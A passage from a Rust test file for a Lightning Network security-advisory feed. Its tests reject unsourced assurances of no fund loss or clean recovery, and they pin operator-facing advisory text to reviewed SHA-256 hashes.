            "Lightning Labs says the node restarts cleanly.",
        ),
        (
            "Guard Dog as the source",
            "Guard Dog says the node restarts cleanly.",
        ),
        (
            "a claim after the source's clause",
            "The project says no funds were lost; the node restarts cleanly.",
        ),
    ] {
        let (broken, number) = with_step(&feed, GOSSIP, step);
        refused(
            assurance_problems(&broken, &index, &corpus),
            &format!("{GOSSIP} step {number}: {LOSS_OR_RECOVERY_LABEL}"),
            case,
        );
    }
    // The same in every other place an operator reads: a question, a note, an
    // inclusion reason, and a corpus record's step, summary and details. The
    // severity reason is brontide's own with its source taken away.
    let mut broken = feed.clone();
    entry_mut(&mut broken, LND_ONION)["questions"][0]["question"] =
        json!("Does LND come back on its own after the crash?");
    refused(
        assurance_problems(&broken, &index, &corpus),
        &format!("{LND_ONION} question 1: {LOSS_OR_RECOVERY_LABEL}"),
        "a question",
    );
    let mut broken = feed.clone();
    entry_mut(&mut broken, BRONTIDE)["severity"]["reason"] = json!(
        "A connected peer can run the node out of memory and take it offline. It restarts cleanly once that peer disconnects."
    );
    refused(
        assurance_problems(&broken, &index, &corpus),
        &format!("{BRONTIDE} severity reason: {LOSS_OR_RECOVERY_LABEL}"),
        "a severity reason",
    );
    let mut broken = index.clone();
    entry_mut(&mut broken, "CVE-2025-46598")["inclusion_reason"] =
        json!("The CPU slowdown causes no fund loss.");
    refused(
        assurance_problems(&feed, &broken, &corpus),
        &format!("CVE-2025-46598 inclusion reason: {LOSS_OR_RECOVERY_LABEL}"),
        "an inclusion reason",
    );
    let broken = with_corpus_step(&corpus, DNS, "If the node stops, it restarts cleanly.");
    let number = corpus_steps(&broken[DNS]).len();
    refused(
        assurance_problems(&feed, &index, &broken),
        &format!("{DNS} corpus playbook step {number}: {LOSS_OR_RECOVERY_LABEL}"),
        "a corpus step",
    );
    for (field, place) in [("summary", "corpus summary"), ("details", "corpus details")] {
        let mut broken = corpus.clone();
        broken.get_mut(DNS).unwrap()[field] =
            json!("LND: a malformed DNS reply can stop the node. There is no fund loss.");
        refused(
            assurance_problems(&feed, &index, &broken),
            &format!("{DNS} {place}: {LOSS_OR_RECOVERY_LABEL}"),
            place,
        );
    }
    let mut broken = corpus.clone();
    let details = broken[BRONTIDE]["details"].as_str().unwrap().to_owned();
    broken.get_mut(BRONTIDE).unwrap()["details"] = json!(format!("{details} {old_brontide}"));
    refused(
        assurance_problems(&feed, &index, &broken),
        &format!("{BRONTIDE} corpus details: {LOSS_OR_RECOVERY_LABEL}"),
        "the old brontide details",
    );
    // A source does not clear the older forms.
    let (broken, number) = with_step(&feed, GOSSIP, "The project says no funds are at risk.");
    refused(
        assurance_problems(&broken, &index, &corpus),
        &format!("{GOSSIP} step {number}: {ASSURANCE_LABEL}"),
        "an older form with a source",
    );

    let passes = |text: &str| !ASSURES.is_match(text) && !claims_no_loss_or_recovery(text);
    // A report that opens by naming its source stays: the three the documents
    // carry. Each one's claim with the source taken away is refused.
    for (case, report, bare) in [
        (
            "the Fedimint report",
            "The project says no federation was affected and no funds were lost.",
            "No federation was affected and no funds were lost.",
        ),
        (
            "the brontide report",
            "The vendor says it restarts cleanly once that peer disconnects.",
            "It restarts cleanly once that peer disconnects.",
        ),
        (
            "the DNS report",
            "The vendor describes a clean restart afterwards.",
            "There is a clean restart afterwards.",
        ),
    ] {
        assert!(passes(report), "a report refused: {case}");
        assert!(
            claims_no_loss_or_recovery(bare),
            "not refused without its source: {case}"
        );
    }
    // Losses stated, and restarts the operator makes, stay.
    for (case, text) in [
        (
            "users lost funds",
            "The project confirmed that attackers exploited this and that users lost funds.",
        ),
        (
            "funds were stolen",
            "Coinkite reports funds were stolen this way.",
        ),
        (
            "could have lost funds",
            "The release notes describe a way a gateway could have lost funds.",
        ),
        (
            "can lose fees",
            "Ride The Lightning operators using Eclair can lose routing fees.",
        ),
        (
            "a stolen macaroon",
            "Upgrading alone does not stop a macaroon that was already stolen from working.",
        ),
        (
            "funds in the exposed wallet",
            "Funds in LND's own on-chain wallet are part of the exposed node.",
        ),
        (
            "damaged data",
            "If the node has already shut down with damaged undo data, reindex it with a fixed version on a supported system; restarting alone does not help.",
        ),
        (
            "restart to resume",
            "If the node has crashed, restart it to resume service.",
        ),
        (
            "restart to clear",
            "If gossip stalls before you can upgrade, restart LND to clear it.",
        ),
        (
            "a restart clears it",
            "The node keeps running; a restart clears the stall, though a graceful shutdown may hang.",
        ),
        (
            "until it restarts",
            "An affected node can stop producing block templates until it restarts.",
        ),
        (
            "restarting does not help",
            "The node shuts down; restarting does not help and a reindex is needed.",
        ),
        (
            "a temporary change",
            "LND operators who use DNS peer bootstrapping need the fix or a temporary configuration change.",
        ),
        ("no channel needed", "No channel is needed."),
    ] {
        assert!(
            passes(text),
            "a statement of loss or an action refused: {case}"
        );
    }
}

/// A change to one feed entry.
type EntryChange = fn(&mut Value);

#[test]
fn every_operator_text_is_pinned_by_hash() {
    let feed = load_feed();
    let index = load_index();
    let corpus = corpus();
    let problems = reviewed_text_problems(&feed, &index, &corpus, REVIEWED_TEXT);
    assert!(problems.is_empty(), "{}", problems.join("\n"));
    // A known text gives its known sha256, and member order does not matter.
    assert_eq!(
        sha256_hex("abc"),
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    );
    assert_eq!(
        canonical(&json!({"b": 1, "a": [2, "x\""]})),
        r#"{"a":[2,"x\""],"b":1}"#
    );

    let refused = |feed: &Value, index: &Value, corpus: &BTreeMap<String, Value>, needle: &str| {
        let problems = reviewed_text_problems(feed, index, corpus, REVIEWED_TEXT);
        assert!(
            problems.iter().any(|problem| problem.contains(needle)),
            "not refused: {needle}\ngot:\n{}",
            problems.join("\n")
        );
    };
    // One changed word in each part, the steps' order swapped, and a target
    // renamed are refused, naming the advisory and the part.
    let changes: [(&str, EntryChange); 5] = [
        ("feed playbook", |entry| {
            entry["playbook"][0] = json!("Check the LND version, for example with lncli version.");
        }),
        ("feed playbook", |entry| {
            entry["playbook"].as_array_mut().unwrap().swap(1, 2);
        }),
        ("feed questions", |entry| {
            entry["questions"][0]["question"] = json!("Which LND release is running?");
        }),
        ("feed notes", |entry| {
            entry["severity"]["reason"] = json!("A remote sender can take LND offline.");
        }),
        ("feed notes", |entry| {
            entry["targets"][0]["product"] = json!("lnd");
        }),
    ];
    for (part, change) in changes {
        let mut broken = feed.clone();
        change(entry_mut(&mut broken, LND_ONION));
        refused(
            &broken,
            &index,
            &corpus,
            &format!("{LND_ONION}: the {part} changed"),
        );
    }
    let mut broken = index.clone();
    entry_mut(&mut broken, LND_ONION)["inclusion_reason"] =
        json!("LND operators need an update path for remote traffic.");
    refused(
        &feed,
        &broken,
        &corpus,
        &format!("{LND_ONION}: the index entry changed"),
    );
    let broken = with_corpus_step(&corpus, LND_ONION, "Check the version again.");
    refused(
        &feed,
        &index,
        &broken,
        &format!("{LND_ONION}: the corpus playbook changed"),
    );
    for field in ["summary", "details"] {
        let mut broken = corpus.clone();
        broken.get_mut(LND_ONION).unwrap()[field] =
            json!("LND: a crafted onion packet can crash the node.");
        refused(
            &feed,
            &index,
            &broken,
            &format!("{LND_ONION}: the corpus summary and details changed"),
        );
    }
    // An unreviewed payment sentence, and a sentence dropped from the
    // Alby Hub corpus playbook only.
    let mut broken = feed.clone();
    let first = &mut entry_mut(&mut broken, BTCPAY_MACAROONS)["playbook"][0];
    *first = json!(format!(
        "{} Use Lightning to cover the test fee.",
        first.as_str().unwrap()
    ));
    refused(
        &broken,
        &index,
        &corpus,
        &format!("{BTCPAY_MACAROONS}: the feed playbook changed"),
    );
    let vendor = vendor_sentence_of(ALBY_HUB).unwrap();
    let mut broken = corpus.clone();
    broken.get_mut(ALBY_HUB).unwrap()["database_specific"]["guard_dog"]["playbook"]
        .as_array_mut()
        .unwrap()
        .retain(|step| step != vendor.as_str());
    refused(
        &feed,
        &index,
        &broken,
        &format!("{ALBY_HUB}: the corpus playbook changed"),
    );
    // A row dropped, a row for an advisory no document has, and a row given
    // twice.
    let check = |table: &[(&str, [&str; 6])], needle: &str| {
        let problems = reviewed_text_problems(&feed, &index, &corpus, table);
        assert!(
            problems.iter().any(|problem| problem.contains(needle)),
            "not refused: {needle}\ngot:\n{}",
            problems.join("\n")
        );
    };
    let (first_id, _) = REVIEWED_TEXT[0];
    check(
        &REVIEWED_TEXT[1..],
        &format!("{first_id}: no row in REVIEWED_TEXT"),
    );
    let mut table = REVIEWED_TEXT.to_vec();
    table.push(("x_unreviewed-2026-extra", REVIEWED_TEXT[0].1));
    check(
        &table,
        "x_unreviewed-2026-extra: in REVIEWED_TEXT but in no document",
    );
    let mut table = REVIEWED_TEXT.to_vec();
    table.push(REVIEWED_TEXT[0]);
    check(
        &table,
        &format!("{first_id}: listed twice in REVIEWED_TEXT"),
    );
}
